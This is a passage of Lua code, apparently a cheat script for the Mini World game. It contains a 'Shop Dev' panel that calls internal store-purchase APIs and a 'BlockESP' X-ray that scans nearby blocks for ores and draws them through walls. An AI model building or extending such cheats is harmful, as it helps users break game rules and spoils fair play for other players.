            if context and context.stopPropagation then context:stopPropagation() end
        end

        renderShopView = function()
            if tolua.isnull(gridContainer) then return end
            gridContainer:removeChildren()
            local total = #state.shopItems
            if total == 0 then
                local mapId, authorUin = getMapInfo()
                lblListStatus:setText("Shop trống (Map:" .. tostring(mapId) .. " Auth:" .. tostring(authorUin) .. ")")
                scrollThumb:setVisible(false)
                return
            end
            local totalRows = math.ceil(total / 2)
            local maxScrollRow = getMaxScrollRow()
            if state.scrollRow < 0 then state.scrollRow = 0 end
            if state.scrollRow > maxScrollRow then state.scrollRow = maxScrollRow end
            lblListStatus:setText(string.format("Có %d vật phẩm (Hàng %d-%d/%d):", total, state.scrollRow + 1, math.min(totalRows, state.scrollRow + state.visibleRows), totalRows))
            if maxScrollRow > 0 then
                scrollThumb:setVisible(true)
                local thumbH = math.max(28, math.floor(trackH * (state.visibleRows / totalRows)))
                local ratio = state.scrollRow / maxScrollRow
                local thumbY = trackY + math.floor((trackH - thumbH) * ratio)
                scrollThumb:setSize(trackW - 4, thumbH)
                scrollThumb:setPosition(trackX + 2, thumbY)
            else
                scrollThumb:setVisible(false)
            end
            local startIdx = state.scrollRow * 2 + 1
            local endIdx = math.min(total, startIdx + state.visibleRows * 2 - 1)
            local slot = 0
            for i = startIdx, endIdx do
                local sku = state.shopItems[i]
                local itemId = tonumber(sku.ItemID)
                if itemId then
                    local col = slot % 2
                    local row = math.floor(slot / 2)
                    slot = slot + 1
                    local card = GComponent:create()
                    card:setSize(212, 62)
                    card:setPosition(col * 222, row * 70)
                    local cardBg = makeRect(212, 62, 0, 0, { r = 0.14, g = 0.17, b = 0.25, a = 1 }, { r = 0.38, g = 0.5, b = 0.75, a = 0.95 }, true)
                    card:addChild(cardBg)
                    local ico = GLoader:create()
                    ico:setPosition(7, 9)
                    ico:setSize(44, 44)
                    if ico.setFill then ico:setFill(1) end
                    ico:setTouchable(false)
                    card:addChild(ico)
                    if MiniuiSetItemIcon then
                        pcall(MiniuiSetItemIcon, itemId, ico)
                    end
                    local nameStr = getItemName(itemId)
                    local price, curName = getPriceInfo(sku)
                    card:addChild(makeText(nameStr, 58, 8, 148, 22, 14, { r = 255, g = 235, b = 150 }))
                    card:addChild(makeText(string.format("%d %s", price, curName), 58, 34, 148, 20, 13, { r = 130, g = 255, b = 160 }))
                    disp:addEventListener(cardBg, UIEventType_Click, function()
                        switchMode("buy", itemId)
                    end)
                    if UIEventType_MouseWheel then
                        disp:addEventListener(cardBg, UIEventType_MouseWheel, onWheelEvent)
                    end
                    gridContainer:addChild(card)
                end
            end
        end

        if UIEventType_MouseWheel then
            disp:addEventListener(panel, UIEventType_MouseWheel, onWheelEvent)
            disp:addEventListener(panelBg, UIEventType_MouseWheel, onWheelEvent)
            disp:addEventListener(listView, UIEventType_MouseWheel, onWheelEvent)
            disp:addEventListener(scrollTrack, UIEventType_MouseWheel, onWheelEvent)
        end

        local scrollingThumb = false
        local function updateScrollFromInput(context)
            local maxRow = getMaxScrollRow()
            if maxRow <= 0 or not context or not context.getInput then return end
            local evt = context:getInput()
            if not evt or not evt.getPosition then return end
            local pos = evt:getPosition()
            local localY = nil
            if scrollTrack.globalToLocal then
                local okLoc, pt = pcall(function() return scrollTrack:globalToLocal(pos) end)
                if okLoc and pt then localY = pt.y end
            end
            if not localY then
                local pPos = panel:getPosition()
                localY = pos.y - (pPos.y + 38 + trackY)
            end
            local ratio = math.max(0, math.min(1, localY / trackH))
            local newRow = math.floor(ratio * maxRow + 0.5)
            if newRow ~= state.scrollRow then
                state.scrollRow = newRow
                renderShopView()
            end
        end
        disp:addEventListener(scrollTrack, UIEventType_TouchBegin, function(obj, context)
            scrollingThumb = true
            if context and context.captureTouch then context:captureTouch() end
            updateScrollFromInput(context)
            if context and context.stopPropagation then context:stopPropagation() end
        end)
        disp:addEventListener(scrollTrack, UIEventType_TouchMove, function(obj, context)
            if not scrollingThumb then return end
            updateScrollFromInput(context)
            if context and context.stopPropagation then context:stopPropagation() end
        end)
        disp:addEventListener(scrollTrack, UIEventType_TouchEnd, function(obj, context)
            scrollingThumb = false
        end)

        local function loadShopList(forceSync)
            if state.isLoading then return end
            state.isLoading = true
            lblListStatus:setText("Đang tải danh sách...")
            threadpool:work(function()
                local loaded = nil
                local mapId, authorUin = getMapInfo()
                pcall(function()
                    if mapId and mapId ~= 0 and authorUin and authorUin ~= 0 then
                        local ok, code, list = pcall(function()
                            return AccountManager:dev_mapstore_get_itemlist(authorUin, mapId, forceSync and true or false)
                        end)
                        if ok and code == ErrorCode.OK and type(list) == "table" and #list > 0 then
                            loaded = list
                        end
                    end
                    if not loaded and DeveloperStoreGetItemlist and mapId and mapId ~= 0 and authorUin and authorUin ~= 0 then
                        local ok2, list2 = pcall(function()
                            return DeveloperStoreGetItemlist(authorUin, mapId)
                        end)
                        if ok2 and type(list2) == "table" and #list2 > 0 then
                            loaded = list2
                        end
                    end
                    if not loaded and GetInst("DevelopStoreDataManager") then
                        local ok3, skuList = pcall(function()
                            return GetInst("DevelopStoreDataManager"):GetStoreSkuList()
                        end)
                        if ok3 and type(skuList) == "table" and #skuList > 0 then
                            loaded = skuList
                        end
                    end
                end)
                local valid = {}
                if type(loaded) == "table" then
                    for _, v in ipairs(loaded) do
                        if v and v.ItemID then
                            table.insert(valid, v)
                        end
                    end
                end
                state.shopItems = valid
                state.scrollRow = 0
                state.isLoading = false
                pcall(renderShopView)
            end)
        end

        listView:addChild((makeButton("Tải lại Shop", 12, 318, 150, 34, { r = 0.25, g = 0.35, b = 0.5, a = 1 }, function()
            loadShopList(true)
        end)))
        listView:addChild((makeButton("Nhập ID tay >", 322, 318, 150, 34, { r = 0.28, g = 0.32, b = 0.45, a = 1 }, function()
            switchMode("buy")
        end)))
        buyView:addChild((makeButton("< Danh sách", 14, 304, 130, 38, { r = 0.28, g = 0.32, b = 0.45, a = 1 }, function()
            switchMode("list")
        end)))
        buyView:addChild((makeButton("MUA NGAY", 156, 304, 314, 38, { r = 0.15, g = 0.55, b = 0.28, a = 1 }, function()
            if state.isBuying then
                lblStatus:setText("Đang xử lý giao dịch...")
                return
            end
            local mapId, authorUin = getMapInfo()
            local itemID = tonumber(inpItemId:getText())
            local itemNum = tonumber(inpNum:getText())
            if not mapId or mapId == 0 or not authorUin or authorUin == 0 then
                lblStatus:setText("Lỗi: Chưa lấy được MapID/AuthorUin!")
                return
            end
            if not itemID or itemID <= 0 or not itemNum or itemNum <= 0 then
                lblStatus:setText("Lỗi: Nhập ID và số lượng hợp lệ!")
                return
            end
            state.isBuying = true
            lblStatus:setText("Đang gửi lệnh mua...")
            local sku = findSkuById(itemID)
            local _, _, cType = getPriceInfo(sku)
            threadpool:work(function()
                local ok, code = pcall(function()
                    local roomId = GetCurrentCSRoomId and GetCurrentCSRoomId() or ""
                    local extend_data = {}
                    if GetInst("ExternalRecommendMgr") and GetInst("ExternalRecommendMgr").OrginazeDeveloperParam then
                        extend_data = GetInst("ExternalRecommendMgr"):OrginazeDeveloperParam() or {}
                    end
                    if cType == 3 then
                        return AccountManager:dev_mapbag_dev_adpoint_buy_item(0, authorUin, mapId, itemID, itemNum, (sku and sku.Desc) or "", roomId, extend_data)
                    else
                        return AccountManager:dev_mapbag_buy_item(0, authorUin, mapId, itemID, itemNum, roomId, extend_data)
                    end
                end)
                state.isBuying = false
                if not ok then
                    lblStatus:setText("Lỗi gọi API: " .. tostring(code))
                    return
                end
                if code == ErrorCode.OK then
                    lblStatus:setText("Mua thành công " .. getItemName(itemID) .. " x" .. itemNum)
                    if ShowGameTipsWithoutFilter then
                        ShowGameTipsWithoutFilter("Mua thành công x" .. itemNum, 3)
                    end
                else
                    local errStr = t_ErrorCodeToString and t_ErrorCodeToString[code] and GetS and GetS(t_ErrorCodeToString[code]) or ""
                    if errStr ~= "" then
                        lblStatus:setText("Thất bại (" .. tostring(code) .. "): " .. errStr)
                    else
                        lblStatus:setText("Mua thất bại, mã lỗi: " .. tostring(code))
                    end
                end
            end)
        end)))

        local function bringToFrontInRoot(curRoot)
            if not curRoot or tolua.isnull(curRoot) then return end
            applyTopPriority(panel)
            if curRoot.setChildIndex and curRoot.numChildren then
                pcall(function()
                    local count = curRoot:numChildren()
                    if count > 0 and panel:getParent() == curRoot then
                        curRoot:setChildIndex(panel, count - 1)
                    end
                end)
            end
        end

        local function attachToCurrentScene()
            local uiMgr = GetInst("MiniUIManager")
            local sceneMgr = GetInst("MiniUISceneMgr")
            local curRoot = sceneMgr and sceneMgr:getCurrentSceneRootNode()
            if (not curRoot or tolua.isnull(curRoot)) and uiMgr and uiMgr.InitUIScene then
                curRoot = uiMgr:InitUIScene()
            end
            if not curRoot or tolua.isnull(curRoot) then return false end
            if curRoot.isVisible and not curRoot:isVisible() then
                curRoot:setVisible(true)
            end
            if panel:getParent() ~= curRoot then
                panel:removeFromParent()
                curRoot:addChild(panel)
            end
            bringToFrontInRoot(curRoot)
            return true
        end

        local function setPanelOpen(open)
            state.isOpen = open
            if state.isOpen then
                loadShopList(false)
                switchMode("list")
            end
            if state.panel and not tolua.isnull(state.panel) then
                state.panel:setVisible(state.isOpen)
                if state.isOpen then
                    attachToCurrentScene()
                end
            end
        end
        state.setPanelOpen = setPanelOpen

        panel:addChild((makeButton("X", 448, 4, 30, 30, { r = 0.65, g = 0.18, b = 0.22, a = 0.95 }, function()
            setPanelOpen(false)
            ShowGameTipsWithoutFilter("#cff5555[Shop Dev] ĐÃ TẮT")
        end)))

        state.schedulerKey = GetInst("MiniUIScheduler"):regGloabel(function()
            local okLoop, errLoop = pcall(function()
                local inGame = ClientCurGame and ClientCurGame:isInGame() and CurWorld ~= nil
                if not inGame then
                    state.isOpen = false
                    if panel:isVisible() then panel:setVisible(false) end
                    state.lastMapId = nil
                    state.shopItems = {}
                    return
                end
                if not state.isOpen then
                    if panel:isVisible() then panel:setVisible(false) end
                    return
                end
                if not attachToCurrentScene() then return end
                if panel:isVisible() ~= state.isOpen then
                    panel:setVisible(state.isOpen)
                end
                local mapId = getMapInfo()
                if mapId and mapId ~= 0 and mapId ~= state.lastMapId then
                    state.lastMapId = mapId
                    loadShopList(false)
                end
                if state.isOpen and state.mode == "buy" then
                    local itemID = tonumber(inpItemId:getText())
                    local itemNum = tonumber(inpNum:getText()) or 0
                    local sku = itemID and findSkuById(itemID) or nil
                    lblItemName:setText("Vật phẩm: " .. (itemID and getItemName(itemID) or "--"))
                    if MiniuiSetItemIcon and itemID ~= state.lastIconItemId then
                        state.lastIconItemId = itemID
                        pcall(MiniuiSetItemIcon, itemID or 0, iconLoader)
                    end
                    if sku then
                        local unitPrice, currencyName = getPriceInfo(sku)
                        local totalCost = unitPrice * math.max(0, itemNum)
                        lblUnitPrice:setText(string.format("Đơn giá: %d %s", unitPrice, currencyName))
                        lblTotalCost:setText(string.format("Cần thiết: %d %s", totalCost, currencyName))
                    else
                        lblUnitPrice:setText("Đơn giá: Không có trong shop map")
                        lblTotalCost:setText("Cần thiết: --")
                    end
                    local acc = AccountManager and AccountManager:getAccountData()
                    if acc then
                        lblBalance:setText(string.format("Hiện có: %d Đậu | %d Xu", acc:getMiniBean() or 0, acc:getMiniCoin() or 0))
                    end
                end
            end)
            if not okLoop then
                print("[DevShopUI Loop Error]", errLoop)
            end
        end, 0.25, 86400000, nil, false)

        return state
    end

    function shopdev()
        if not IsInMap() then
            ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
            return
        end
        local state = InitShopDev()
        if not state then return end
        local nextOpen = not state.isOpen
        state.setPanelOpen(nextOpen)
        if nextOpen then
            ShowGameTipsWithoutFilter("#c00ff00[Shop Dev] ĐÃ BẬT")
        else
            ShowGameTipsWithoutFilter("#cff5555[Shop Dev] ĐÃ TẮT")
        end
    end
end

do
    if BlockESP and BlockESP.Stop then
        pcall(function() BlockESP:Stop() end)
    end
    if _G.BlockESP_KeyTimer then
        pcall(function() GetInst("MiniUIScheduler"):unreg(_G.BlockESP_KeyTimer) end)
        _G.BlockESP_KeyTimer = nil
    end

    BlockESP = BlockESP or {}
    BlockESP.enabled = false
    BlockESP.xrayEnabled = false
    BlockESP.targetEnabled = false
    BlockESP.timerKey = nil
    BlockESP.keyTimerKey = nil
    BlockESP.container = nil
    BlockESP.hasLoggedError = false
    BlockESP.hasLoggedScanError = false
    BlockESP.hasLoggedRenderError = false
    BlockESP.xrayPool = {}
    BlockESP.targetEdges = {}
    BlockESP.targetBox2D = nil
    BlockESP.targetBg = nil
    BlockESP.targetLabel = nil
    BlockESP.statusLabel = nil

    local DEFAULT_ORE_NAMES = {
        [34]  = "Khối Sao / Kim Cương",
        [400] = "Quặng Than",
        [401] = "Quặng Sắt",
        [403] = "Quặng Vàng",
        [404] = "Quặng Kim Cương",
        [405] = "Quặng Lam Ngọc",
        [406] = "Quặng Điện Năng",
        [407] = "Quặng Lục Bảo",
        [445] = "Quặng Titan",
        [446] = "Quặng Bạch Kim",
        [447] = "Quặng Đồng Tinh Thể",
        [448] = "Quặng Huỳnh Quang",
        [451] = "Quặng Tinh Thể Hồng",
        [452] = "Quặng Băng Lam",
        [453] = "Quặng Lưu Huỳnh",
        [454] = "Quặng Tử Tinh Lam",
        [455] = "Quặng Lục Tinh Thể",
        [598] = "Quặng Hỏa Diệm Tinh",
    }

    BlockESP.XRAY_CONFIG = {
        [34]  = { color = {r = 1.0,  g = 0.15, b = 0.85, a = 1} },
        [400] = { color = {r = 0.65, g = 0.65, b = 0.70, a = 1} },
        [401] = { color = {r = 0.95, g = 0.70, b = 0.45, a = 1} },
        [403] = { color = {r = 1.0,  g = 0.85, b = 0.0,  a = 1} },
        [404] = { color = {r = 0.0,  g = 0.95, b = 1.0,  a = 1} },
        [405] = { color = {r = 0.20, g = 0.50, b = 1.0,  a = 1} },
        [406] = { color = {r = 1.0,  g = 0.15, b = 0.15, a = 1} },
        [407] = { color = {r = 0.0,  g = 1.0,  b = 0.35, a = 1} },
        [445] = { color = {r = 0.75, g = 0.25, b = 1.0,  a = 1} },
        [446] = { color = {r = 0.0,  g = 0.85, b = 0.75, a = 1} },
        [447] = { color = {r = 1.0,  g = 0.50, b = 0.0,  a = 1} },
        [448] = { color = {r = 0.65, g = 1.0,  b = 0.15, a = 1} },
        [451] = { color = {r = 1.0,  g = 0.40, b = 0.65, a = 1} },
        [452] = { color = {r = 0.35, g = 0.85, b = 1.0,  a = 1} },
        [453] = { color = {r = 0.95, g = 1.0,  b = 0.30, a = 1} },
        [454] = { color = {r = 0.55, g = 0.15, b = 0.95, a = 1} },
        [455] = { color = {r = 0.20, g = 0.95, b = 0.60, a = 1} },
        [598] = { color = {r = 1.0,  g = 0.35, b = 0.10, a = 1} },
    }

    BlockESP.config = {
        halfSize = 64,
        minY = 0,
        maxY = 150,
        scanBudgetMs = 2,
        rescanDistance = 64,
        maxDisplay = 128,
        maxRenderDist = 0,
        lineThickness = 2,
        targetThickness = 3,
        targetReachDist = 3500,
        targetColor = {r = 0, g = 0.95, b = 1, a = 1},
        hotkeyTarget = 113,
        hotkeyXRay = 114,
    }

    local function IsKeyPressed(keyCode)
        if CommonUtil and CommonUtil.GetAsyncKeyState then
            local ok, ret = pcall(function() return CommonUtil:GetAsyncKeyState(keyCode) end)
            if ok and ret then return true end
        end
        if CurMainPlayer and CurMainPlayer.getPCControl then
            local ok, ret = pcall(function()
                local pcCtrl = CurMainPlayer:getPCControl()
                return pcCtrl and pcCtrl.GetKey and pcCtrl:GetKey(keyCode)
            end)
            if ok and ret then return true end
        end
        return false
    end

    local function GetPlayerPos()
        if not CurMainPlayer or not CurMainPlayer.getPosition then
            return nil, nil, nil
        end
        local ok, px, py, pz = pcall(function() return CurMainPlayer:getPosition(0, 0, 0) end)
        if ok and px and py and pz then
            return px, py, pz
        end
        return nil, nil, nil
    end

    local fastGetBlockID = nil

    local function DetectBlockGetter(playerBx, playerBy, playerBz)
        if fastGetBlockID then return fastGetBlockID end

        playerBx = playerBx or 0
        playerBy = playerBy or 0
        playerBz = playerBz or 0
        local testY = math.max(0, playerBy - 1)

        if CurWorld and CurWorld.getBlockID then
            local ok, r1, r2 = pcall(function()
                return CurWorld:getBlockID(playerBx, testY, playerBz)
            end)
            if ok then
                if r2 ~= nil and type(r2) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        local _, id = CurWorld:getBlockID(bx, by, bz)
                        return id or 0
                    end
                    return fastGetBlockID
                elseif r1 ~= nil and type(r1) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        return CurWorld:getBlockID(bx, by, bz) or 0
                    end
                    return fastGetBlockID
                end
            end
        end

        if Block and Block.getBlockID then
            local ok, r1, r2 = pcall(function()
                return Block:getBlockID(playerBx, testY, playerBz)
            end)
            if ok then
                if r2 ~= nil and type(r2) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        local _, id = Block:getBlockID(bx, by, bz)
                        return id or 0
                    end
                    return fastGetBlockID
                elseif r1 ~= nil and type(r1) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        return Block:getBlockID(bx, by, bz) or 0
                    end
                    return fastGetBlockID
                end
            end
        end

        if GameVM and GameVM.Block and GameVM.Block.getBlockID then
            local ok, r1, r2 = pcall(function()
                return GameVM.Block:getBlockID(playerBx, testY, playerBz)
            end)
            if ok then
                if r2 ~= nil and type(r2) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        local _, id = GameVM.Block:getBlockID(bx, by, bz)
                        return id or 0
                    end
                    return fastGetBlockID
                elseif r1 ~= nil and type(r1) == "number" then
                    fastGetBlockID = function(bx, by, bz)
                        return GameVM.Block:getBlockID(bx, by, bz) or 0
                    end
                    return fastGetBlockID
                end
            end
        end

        fastGetBlockID = function(bx, by, bz)
            if CurWorld and CurWorld.getBlockID then
                local ok, r1, r2 = pcall(function() return CurWorld:getBlockID(bx, by, bz) end)
                if ok then
                    if r2 and type(r2) == "number" and r2 > 0 then return r2 end
                    if r1 and type(r1) == "number" and r1 > 0 then return r1 end
                end
            end
            return 0
        end
        return fastGetBlockID
    end

    BlockESP.nameCache = {}

    local function GetBlockName(blockId)
        if not blockId or blockId <= 0 then return "Không khí" end
        if BlockESP.nameCache[blockId] then
            return BlockESP.nameCache[blockId]
        end

        local name = nil

        pcall(function()
            if BlockDefCsv and BlockDefCsv.get then
                local def = BlockDefCsv:get(blockId, false) or BlockDefCsv:get(blockId)
                if def and def.Name and def.Name ~= "" then
                    name = def.Name
                end
            end
        end)

        if not name then
            pcall(function()
                if Block and Block.GetBlockDefName then
                    local ret, n = Block:GetBlockDefName(blockId)
                    if (ret == 0 or ret == true or ret == ErrorCode.OK) and n and n ~= "" then
                        name = n
                    elseif type(ret) == "string" and ret ~= "" then
                        name = ret
                    end
                end
            end)
        end

        if not name then
            pcall(function()
                if GameVM and GameVM.Block and GameVM.Block.GetBlockDefName then
                    local ret, n = GameVM.Block:GetBlockDefName(blockId)
                    if (ret == 0 or ret == true or ret == ErrorCode.OK) and n and n ~= "" then
                        name = n
                    end
                end
            end)
        end

        if not name then
            pcall(function()
                if ItemDefCsv and ItemDefCsv.get then
                    local def = ItemDefCsv:get(blockId, false) or ItemDefCsv:get(blockId)
                    if def and def.Name and def.Name ~= "" then
                        name = def.Name
                    end
                end
            end)
        end

        if not name and DEFAULT_ORE_NAMES[blockId] then
            name = DEFAULT_ORE_NAMES[blockId]
        end

        name = name or string.format("Block #%d", blockId)
        BlockESP.nameCache[blockId] = name
        return name
    end

    local SPIRAL_OFFSETS = nil
    local TOTAL_COLS = 0
    local function EnsureSpiralOffsets()
        if SPIRAL_OFFSETS then return end
        SPIRAL_OFFSETS = {}
        local r = 64
        for dx = -r, r - 1 do
            for dz = -r, r - 1 do
                table.insert(SPIRAL_OFFSETS, {
                    dx = dx,
                    dz = dz,
                    dist2 = dx * dx + dz * dz
                })
            end
        end
        table.sort(SPIRAL_OFFSETS, function(a, b) return a.dist2 < b.dist2 end)
        TOTAL_COLS = #SPIRAL_OFFSETS
    end

    BlockESP.scanColIndex = 1
    BlockESP.scanCenterBx = 0
    BlockESP.scanCenterBz = 0
    BlockESP.scanState = "SCANNING"
    BlockESP.idleStartTime = 0
    BlockESP.foundOresMap = {}
    BlockESP.totalOresFound = 0
    BlockESP.cachedSortedOres = {}
    BlockESP.lastSortTime = 0

    function BlockESP:InitUI()
        if self.container then
            pcall(function() self.container:removeFromParent() end)
            self.container = nil
        end

        local root = GRoot:getInstance()
        if not root then return end

        local screenW = root:getWidth()
        local screenH = root:getHeight()

        local c = GComponent:create()
        c:setSize(screenW, screenH)
        c:setPosition(0, 0)
        c:setSortingOrder(99995)
        c:setTouchable(false)

        local targetBox2D = GGraph:create()
        targetBox2D:setTouchable(false)
        targetBox2D:setVisible(false)
        c:addChild(targetBox2D)
        self.targetBox2D = targetBox2D

        self.targetEdges = {}
        for i = 1, 12 do
            local edge = GGraph:create()
            edge:setTouchable(false)
            pcall(function() edge:setPivot(0, 0.5, true) end)
            edge:setVisible(false)
            c:addChild(edge)
            table.insert(self.targetEdges, edge)
        end

        local targetBg = GGraph:create()
        targetBg:setTouchable(false)
        targetBg:setVisible(false)
        c:addChild(targetBg)
        self.targetBg = targetBg

        local targetLbl = GBasicTextField:create()
        targetLbl:setSize(320, 48)
        targetLbl:setFontSize(13)
        targetLbl:setColor({r = 255, g = 255, b = 255})
        targetLbl:setTouchable(false)
        targetLbl:setVisible(false)
        c:addChild(targetLbl)
        self.targetLabel = targetLbl

        local statusLbl = GBasicTextField:create()
        statusLbl:setSize(650, 65)
        statusLbl:setPosition(15, 15)
        statusLbl:setFontSize(13)
        statusLbl:setColor({r = 0, g = 235, b = 255})
        statusLbl:setTouchable(false)
        c:addChild(statusLbl)
        self.statusLabel = statusLbl

        root:addChild(c)
        self.container = c
        self.xrayPool = {}
        self:UpdateStatusText()
    end

    function BlockESP:UpdateStatusText()
        if not self.statusLabel then return end

        local modeStr = ""
        if self.xrayEnabled and self.targetEnabled then
            modeStr = "[F2 Viền: BẬT | F3 X-Ray: BẬT]"
        elseif self.targetEnabled and not self.xrayEnabled then
            modeStr = "[F2 Viền: BẬT | F3 X-Ray: TẮT]"
        elseif not self.targetEnabled and self.xrayEnabled then
            modeStr = "[F2 Viền: TẮT | F3 X-Ray: BẬT]"
        else
            modeStr = "[ĐÃ TẮT TOÀN BỘ]"
        end

        if not self.xrayEnabled and not self.targetEnabled then
            self.statusLabel:setText("")
            return
        end

        if not self.xrayEnabled and self.targetEnabled then
            local text = string.format(
                "Viền ESP: %s\n" ..
                "Ngắm khối để xem thông tin | Phím [F2]: Tắt viền | Phím [F3]: Bật X-Ray quặng",
                modeStr
            )
            self.statusLabel:setText(text)
            return
        end

        local totalCols = TOTAL_COLS > 0 and TOTAL_COLS or 1
        local scannedCols = math.min(self.scanColIndex - 1, totalCols)
        local pct = math.floor((scannedCols / totalCols) * 100)
        if pct > 100 then pct = 100 end
        local maxDisplay = self.config.maxDisplay
        local drawingCount = (maxDisplay and maxDisplay > 0) and math.min(#self.cachedSortedOres, maxDisplay) or #self.cachedSortedOres
        local drawDesc = (maxDisplay and maxDisplay > 0) and string.format("%d quặng gần nhất", drawingCount) or string.format("Tất cả %d quặng", drawingCount)

        local minY = self.config.minY or 0
        local maxY = self.config.maxY or 85
        local scanInfo = ""
        if self.scanState == "IDLE" and self.scanColIndex > totalCols then
            scanInfo = "Xong 100% (Chờ di chuyển)"
        else
            scanInfo = string.format("%d%% (%d/%d cột)", pct, scannedCols, totalCols)
        end

        local text = string.format(
            "Viền ESP: %s\n" ..
            "Phạm vi: 128x128 (8x8 chunk), Y: %d-%d | Quét: %s\n" ..
            "Tìm thấy: %d quặng | Đang vẽ: %s | [F2]: Viền [%s] | [F3]: X-Ray [%s]",
            modeStr, minY, maxY, scanInfo,
            self.totalOresFound or 0, drawDesc,
            self.targetEnabled and "BẬT" or "TẮT",
            self.xrayEnabled and "BẬT" or "TẮT"
        )
        self.statusLabel:setText(text)
    end

    function BlockESP:GetXRayTag(index)
        if self.xrayPool[index] then
            return self.xrayPool[index]
        end

        local box2D = GGraph:create()
        box2D:setTouchable(false)
        box2D:setVisible(false)
        self.container:addChild(box2D)

        local edges3D = {}
        for i = 1, 12 do
            local edge = GGraph:create()
            edge:setTouchable(false)
            pcall(function() edge:setPivot(0, 0.5, true) end)
            edge:setVisible(false)
            self.container:addChild(edge)
            table.insert(edges3D, edge)
        end

        local label = GBasicTextField:create()
        label:setSize(220, 20)
        label:setFontSize(12)
        label:setTouchable(false)
        label:setVisible(false)
        self.container:addChild(label)

        local tag = {
            box2D = box2D,
            edges3D = edges3D,
            label = label,
            Hide = function(t)
                t.box2D:setVisible(false)
                for i = 1, #t.edges3D do
                    t.edges3D[i]:setVisible(false)
                end
                t.label:setVisible(false)
            end
        }

        self.xrayPool[index] = tag
        return tag
    end

    local function ClipAndDrawLine(graph, p1, p2, eye, lookDir, thickness, color, scrW, scrH)
        thickness = thickness or 2
        color = color or {r = 1, g = 1, b = 1, a = 1}
        local z1 = (p1.x - eye.x) * lookDir.x + (p1.y - eye.y) * lookDir.y + (p1.z - eye.z) * lookDir.z
        local z2 = (p2.x - eye.x) * lookDir.x + (p2.y - eye.y) * lookDir.y + (p2.z - eye.z) * lookDir.z
        local NEAR_PLANE = 25

        if z1 <= NEAR_PLANE and z2 <= NEAR_PLANE then
            graph:setVisible(false)
            return
        end

        local ax, ay, az = p1.x, p1.y, p1.z
        local bx, by, bz = p2.x, p2.y, p2.z

        if z1 < NEAR_PLANE then
            local t = (NEAR_PLANE - z1) / (z2 - z1)
            ax = p1.x + t * (p2.x - p1.x); ay = p1.y + t * (p2.y - p1.y); az = p1.z + t * (p2.z - p1.z)
        elseif z2 < NEAR_PLANE then
            local t = (NEAR_PLANE - z2) / (z1 - z2)
            bx = p2.x + t * (p1.x - p2.x); by = p2.y + t * (p1.y - p2.y); bz = p2.z + t * (p1.z - p2.z)
        end

        local sx1, sy1 = CurMainPlayer:getPointToScreen(0, 0, ax, ay, az)
        local sx2, sy2 = CurMainPlayer:getPointToScreen(0, 0, bx, by, bz)
        if not sx1 or not sy1 or not sx2 or not sy2 then
            graph:setVisible(false)
            return
        end

        scrW = scrW or 1920
        scrH = scrH or 1080
        local margin = 300
        if (sx1 < -margin and sx2 < -margin) or (sx1 > scrW + margin and sx2 > scrW + margin) or
           (sy1 < -margin and sy2 < -margin) or (sy1 > scrH + margin and sy2 > scrH + margin) then
            graph:setVisible(false)
            return
        end

        local dx = sx2 - sx1
        local dy = sy2 - sy1
        local lineLen = math.sqrt(dx * dx + dy * dy)
        if lineLen < 1 or lineLen > 2500 then
            graph:setVisible(false)
            return
        end

        local angle = math.deg(math.atan2(dy, dx))
        graph:setPosition(sx1, sy1)
        graph:setSize(lineLen, math.max(thickness, 2))
        graph:setRotation(angle)
        graph:drawRect(lineLen, math.max(thickness, 2), 1, color, color)
        graph:setVisible(true)
    end

    local CUBE_EDGES = {
        {1, 2}, {2, 3}, {3, 4}, {4, 1},
        {5, 6}, {6, 7}, {7, 8}, {8, 5},
        {1, 5}, {2, 6}, {3, 7}, {4, 8}
    }

    local function DrawCube(edgesPool, bx, by, bz, eye, look, color, thickness, scrW, scrH)
        local x0, x1 = bx * 100, (bx + 1) * 100
        local y0, y1 = by * 100, (by + 1) * 100
        local z0, z1 = bz * 100, (bz + 1) * 100

        local V = {
            {x = x0, y = y0, z = z0}, {x = x1, y = y0, z = z0},
            {x = x1, y = y0, z = z1}, {x = x0, y = y0, z = z1},
            {x = x0, y = y1, z = z0}, {x = x1, y = y1, z = z0},
            {x = x1, y = y1, z = z1}, {x = x0, y = y1, z = z1},
        }

        for i = 1, 12 do
            local def = CUBE_EDGES[i]
            ClipAndDrawLine(edgesPool[i], V[def[1]], V[def[2]], eye, look, thickness, color, scrW, scrH)
        end
    end

    local function ScanOneColumn(bx, bz, cfg, minY, maxY, oresMap)
        local getBlock = fastGetBlockID
        if not getBlock then return 0 end

        local newFound = 0
        for by = minY, maxY do
            local id = getBlock(bx, by, bz)
            if id and cfg[id] then
                local key = (bx + 32768) * 100000000 + (by * 100000) + (bz + 32768)
                if not oresMap[key] then
                    newFound = newFound + 1
                end
                oresMap[key] = {
                    bx = bx, by = by, bz = bz, id = id, key = key
                }
            end
        end
        return newFound
    end

    function BlockESP:ImmediateFastScan(centerBx, centerBz)
        if not self.xrayEnabled then return end
        EnsureSpiralOffsets()
        local cfg = self.XRAY_CONFIG
        local minY = self.config.minY or 0
        local maxY = self.config.maxY or 85

        local count = math.min(8, TOTAL_COLS)
        for i = 1, count do
            local offset = SPIRAL_OFFSETS[i]
            local bx = centerBx + offset.dx
            local bz = centerBz + offset.dz
            local added = ScanOneColumn(bx, bz, cfg, minY, maxY, self.foundOresMap)
            self.totalOresFound = self.totalOresFound + added
        end
    end

    function BlockESP:CoroutineScanner()
        EnsureSpiralOffsets()
        while self.enabled do
            local maxTimePerFrame = (self.config.scanBudgetMs or 5) / 1000
            if self.xrayEnabled then
                local px, py, pz = GetPlayerPos()
                if px and py and pz then
                    local pBx = math.floor(px / 100)
                    local pBz = math.floor(pz / 100)
                    local shiftX = math.abs(pBx - self.scanCenterBx)
                    local shiftZ = math.abs(pBz - self.scanCenterBz)

                    local rescanDist = self.config.rescanDistance or 48
                    if shiftX >= rescanDist or shiftZ >= rescanDist then
                        self.scanCenterBx = pBx
                        self.scanCenterBz = pBz
                        self:ImmediateFastScan(pBx, pBz)
                        self.scanColIndex = 1
                        self.scanState = "SCANNING"
                        self:UpdateStatusText()
                    end
                end

                if self.scanState == "SCANNING" then
                    local startTime = os.clock()
                    local cfg = self.XRAY_CONFIG
                    local minY = self.config.minY or 0
                    local maxY = self.config.maxY or 85
                    local centerBx = self.scanCenterBx
